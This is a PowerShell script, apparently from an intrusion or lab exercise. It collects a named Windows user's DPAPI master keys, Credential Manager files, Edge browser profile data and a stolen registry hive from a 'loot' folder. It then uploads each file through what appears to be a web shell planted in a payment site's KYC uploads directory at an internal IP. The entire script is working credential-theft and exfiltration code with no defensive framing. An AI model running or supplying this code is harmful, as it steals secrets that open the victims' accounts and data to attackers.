$ErrorActionPreference='Continue'
$W='ws03'; $U='d.okafor'; $S='S-1-5-21-2125119760-3374649821-188723107-1120'; $P='C:\Temp\push'; New-Item -ItemType Directory -Force $P | Out-Null
$wc=New-Object Net.WebClient
$R="C:\Users\$U"
$srcs=@()
$srcs += (Get-ChildItem -Force "$R\AppData\Roaming\Microsoft\Protect\$S" -File -EA 0)
$srcs += (Get-ChildItem -Force "$R\AppData\Local\Microsoft\Credentials" -File -Recurse -EA 0)
$srcs += (Get-ChildItem -Force "$R\AppData\Roaming\Microsoft\Credentials" -File -Recurse -EA 0)
$srcs += (Get-ChildItem -Force "$R\AppData\Local\Microsoft\Edge\User Data" -File -EA 0)
$srcs += (Get-ChildItem -Force "$R\AppData\Local\Microsoft\Edge\User Data\Default" -File -EA 0)
$srcs += (Get-Item -Force "C:\Temp\loot\$W\NTUSER.DAT" -EA 0)
"COUNT=" + $srcs.Count
foreach($f in $srcs){
  $rel=$f.FullName.Replace('C:\Users\'+$U+'\','').Replace('C:\Temp\loot\'+$W+'\','')
  $n="i230_$W" + '__' + ($rel -replace '\\','__' -replace ' ','_')
  $t="$P\$n"
  $ok=$false
  for($i=0;$i -lt 4;$i++){ & cmd.exe /c "copy /b /y `"$($f.FullName)`" `"$t`"" 2>&1 | Out-Null; if((Get-Item $t -EA 0).Length -gt 0){$ok=$true;break}; Start-Sleep 2 }
  if($ok){ try{ $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n, $t) | Out-Null; "UP $((Get-Item $t).Length) $n" } catch { "UPERR $($_.Exception.Message) $n" } } else { "COPYFAIL $rel" }
}
"=== END"
